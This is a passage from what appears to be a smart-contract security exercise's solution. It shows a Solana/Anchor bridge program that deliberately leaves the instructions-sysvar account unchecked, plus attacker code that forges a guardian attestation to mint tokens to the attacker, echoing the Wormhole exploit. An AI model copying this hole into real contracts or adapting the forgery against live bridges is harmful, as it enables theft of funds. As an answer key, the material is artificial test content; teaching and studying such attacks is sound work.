        let transfer = &mut ctx.accounts.transfer;
        require!(!transfer.completed, BridgeError::AlreadyCompleted);
        let votes = transfer.verified.iter().filter(|v| **v).count();
        require!(votes >= QUORUM, BridgeError::NoQuorum);
        transfer.completed = true;
        let seeds: &[&[u8]] = &[b"mint_auth", &[ctx.bumps.mint_auth]];
        token::mint_to(
            CpiContext::new_with_signer(
                ctx.accounts.token_program.key(),
                MintTo {
                    mint: ctx.accounts.wrapped_mint.to_account_info(),
                    to: ctx.accounts.recipient_token.to_account_info(),
                    authority: ctx.accounts.mint_auth.to_account_info(),
                },
                &[seeds],
            ),
            transfer.amount,
        )
    }
}

/// What `verify_signatures` learns from one instruction of the sysvar data.
struct SysvarInstruction {
    program_id: Pubkey,
    signers: Vec<Pubkey>,
    data: Vec<u8>,
}

fn bytes_at(data: &[u8], at: usize, len: usize) -> Result<&[u8]> {
    let end = at.checked_add(len).ok_or(BridgeError::MalformedSysvar)?;
    Ok(data.get(at..end).ok_or(BridgeError::MalformedSysvar)?)
}

fn u16_at(data: &[u8], at: usize) -> Result<u16> {
    let bytes = bytes_at(data, at, 2)?;
    Ok(u16::from_le_bytes([bytes[0], bytes[1]]))
}

fn key_at(data: &[u8], at: usize) -> Result<Pubkey> {
    Ok(Pubkey::try_from(bytes_at(data, at, 32)?).map_err(|_| BridgeError::MalformedSysvar)?)
}

/// The index of the running instruction: the last two bytes of the sysvar data.
fn current_index(data: &[u8]) -> Result<u16> {
    let at = data
        .len()
        .checked_sub(2)
        .ok_or(BridgeError::MalformedSysvar)?;
    u16_at(data, at)
}

/// Reads instruction `index` out of the sysvar data (see the layout in the statement).
fn instruction_at(data: &[u8], index: u16) -> Result<SysvarInstruction> {
    require!(index < u16_at(data, 0)?, BridgeError::MalformedSysvar);
    let start = usize::from(u16_at(data, 2 + 2 * usize::from(index))?);
    let accounts = usize::from(u16_at(data, start)?);
    let mut at = start + 2;
    let mut signers = Vec::new();
    for _ in 0..accounts {
        let flags = bytes_at(data, at, 1)?[0];
        if flags & 1 != 0 {
            signers.push(key_at(data, at + 1)?);
        }
        at += 33;
    }
    let program_id = key_at(data, at)?;
    let len = usize::from(u16_at(data, at + 32)?);
    let payload = bytes_at(data, at + 34, len)?.to_vec();
    Ok(SysvarInstruction {
        program_id,
        signers,
        data: payload,
    })
}

fn record_attestation(
    bridge: &Bridge,
    transfer: &mut Account<PendingTransfer>,
    sysvar_data: &[u8],
) -> Result<()> {
    let current = current_index(sysvar_data)?;
    require!(current > 0, BridgeError::NoPreviousInstruction);
    let previous = instruction_at(sysvar_data, current - 1)?;
    require_keys_eq!(
        previous.program_id,
        crate::ID,
        BridgeError::NotAnAttestation
    );
    let target = transfer.key();
    require!(
        previous.data == instruction::Attest { target }.data(),
        BridgeError::NotAnAttestation
    );
    for (verified, guardian) in transfer.verified.iter_mut().zip(&bridge.guardians) {
        if previous.signers.contains(guardian) {
            *verified = true;
        }
    }
    Ok(())
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(
        init,
        payer = payer,
        space = 8 + Bridge::INIT_SPACE,
        seeds = [b"bridge"],
        bump
    )]
    pub bridge: Account<'info, Bridge>,
    pub wrapped_mint: Account<'info, Mint>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(id: u64)]
pub struct PostTransfer<'info> {
    #[account(
        init,
        payer = payer,
        space = 8 + PendingTransfer::INIT_SPACE,
        seeds = [b"transfer", id.to_le_bytes().as_ref()],
        bump
    )]
    pub transfer: Account<'info, PendingTransfer>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

/// The guardians are the `remaining_accounts` (signers).
#[derive(Accounts)]
pub struct Attest {}

#[derive(Accounts)]
pub struct VerifySignatures<'info> {
    #[account(seeds = [b"bridge"], bump)]
    pub bridge: Account<'info, Bridge>,
    #[account(mut)]
    pub transfer: Account<'info, PendingTransfer>,
    /// CHECK: the instructions sysvar; the handler reads the previous instruction out of its data.
    pub instructions: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct CompleteTransfer<'info> {
    #[account(seeds = [b"bridge"], bump, has_one = wrapped_mint)]
    pub bridge: Account<'info, Bridge>,
    #[account(mut)]
    pub transfer: Account<'info, PendingTransfer>,
    #[account(mut)]
    pub wrapped_mint: Account<'info, Mint>,
    #[account(mut, address = transfer.recipient, token::mint = wrapped_mint)]
    pub recipient_token: Account<'info, TokenAccount>,
    /// CHECK: PDA that is the mint authority of the wrapped mint; it only signs the mint.
    #[account(seeds = [b"mint_auth"], bump)]
    pub mint_auth: UncheckedAccount<'info>,
    pub token_program: Program<'info, Token>,
}

#[account]
#[derive(InitSpace)]
pub struct Bridge {
    pub guardians: [Pubkey; GUARDIANS],
    pub wrapped_mint: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct PendingTransfer {
    pub id: u64,
    pub amount: u64,
    /// The token account that receives the wrapped tokens.
    pub recipient: Pubkey,
    /// `verified[i]` is true once guardian `i` has been seen as a signer of an attestation.
    pub verified: [bool; GUARDIANS],
    pub completed: bool,
}

#[error_code]
pub enum BridgeError {
    #[msg("the instructions sysvar data is malformed")]
    MalformedSysvar,
    #[msg("verify_signatures must come after an attestation in the transaction")]
    NoPreviousInstruction,
    #[msg("the previous instruction is not an attestation of this transfer")]
    NotAnAttestation,
    #[msg("the account is not the instructions sysvar")]
    NotTheInstructionsSysvar,
    #[msg("fewer than QUORUM guardians are verified")]
    NoQuorum,
    #[msg("the transfer was already completed")]
    AlreadyCompleted,
}

/// What the attacker has to work with.
#[derive(Clone, Debug)]
pub struct Kit {
    /// Pays the fees and signs every step.
    pub attacker: Pubkey,
    /// The attacker's token account of the wrapped mint; it will receive the forged mint.
    pub attacker_token: Pubkey,
    /// An address that the harness fills with `Attack::fake_sysvar_data` before step 1.
    pub fake_sysvar: Pubkey,
    pub bridge: Pubkey,
    pub wrapped_mint: Pubkey,
    pub mint_auth: Pubkey,
    /// Public: they are stored in the `Bridge` account.
    pub guardians: [Pubkey; GUARDIANS],
    /// An id that no transfer uses yet.
    pub transfer_id: u64,
}

/// The attacker's plan.
#[derive(Clone, Debug)]
pub struct Attack {
    /// The bytes of the fake instructions-sysvar account.
    pub fake_sysvar_data: Vec<u8>,
    /// Sent in order, one transaction each, signed by the attacker only.
    pub steps: Vec<Instruction>,
}

/// The address of the pending transfer with this id.
pub fn transfer_address(id: u64) -> Pubkey {
    Pubkey::find_program_address(&[b"transfer", &id.to_le_bytes()], &crate::ID).0
}

/// The instructions sysvar data of a transaction made of `instructions`, while instruction `current_index` runs.
pub fn serialize_instructions(instructions: &[Instruction], current_index: u16) -> Vec<u8> {
    let bodies: Vec<Vec<u8>> = instructions
        .iter()
        .map(|ix| {
            let mut body = Vec::new();
            body.extend_from_slice(&(ix.accounts.len() as u16).to_le_bytes());
            for meta in &ix.accounts {
                body.push(u8::from(meta.is_signer) | (u8::from(meta.is_writable) << 1));
                body.extend_from_slice(meta.pubkey.as_ref());
            }
            body.extend_from_slice(ix.program_id.as_ref());
            body.extend_from_slice(&(ix.data.len() as u16).to_le_bytes());
            body.extend_from_slice(&ix.data);
            body
        })
        .collect();
    let mut out = Vec::new();
    out.extend_from_slice(&(instructions.len() as u16).to_le_bytes());
    let mut offset = 2 + 2 * instructions.len();
    for body in &bodies {
        out.extend_from_slice(&(offset as u16).to_le_bytes());
        offset += body.len();
    }
    for body in &bodies {
        out.extend_from_slice(body);
    }
    out.extend_from_slice(&current_index.to_le_bytes());
    out
}

/// The forgery: the fake sysvar bytes and the three steps (`post_transfer`, `verify_signatures`, `complete_transfer`).
pub fn attack(kit: &Kit) -> Attack {
    let transfer = transfer_address(kit.transfer_id);
    let ghost_attestation = Instruction {
        program_id: crate::ID,
        accounts: kit
            .guardians
            .iter()
            .map(|guardian| AccountMeta::new_readonly(*guardian, true))
            .collect(),
        data: instruction::Attest { target: transfer }.data(),
    };
    let verify = Instruction {
        program_id: crate::ID,
        accounts: accounts::VerifySignatures {
            bridge: kit.bridge,
            transfer,
            instructions: kit.fake_sysvar,
        }
        .to_account_metas(None),
        data: instruction::VerifySignatures {}.data(),
    };
    let post = Instruction {
        program_id: crate::ID,
        accounts: accounts::PostTransfer {
            transfer,
            payer: kit.attacker,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::PostTransfer {
            id: kit.transfer_id,
            amount: FORGED_AMOUNT,
            recipient: kit.attacker_token,
        }
        .data(),
    };
    let complete = Instruction {
        program_id: crate::ID,
        accounts: accounts::CompleteTransfer {
            bridge: kit.bridge,
            transfer,
            wrapped_mint: kit.wrapped_mint,
            recipient_token: kit.attacker_token,
            mint_auth: kit.mint_auth,
            token_program: anchor_spl::token::ID,
        }
        .to_account_metas(None),
        data: instruction::CompleteTransfer {}.data(),
    };
    Attack {
        fake_sysvar_data: serialize_instructions(&[ghost_attestation, verify.clone()], 1),
        steps: vec![post, verify, complete],
    }
}
```

Full tested solution: [`anchor/solutions/p1328_wormhole_sysvar_spoof_replay/src/lib.rs`](../anchor/solutions/p1328_wormhole_sysvar_spoof_replay/src/lib.rs)

</details>
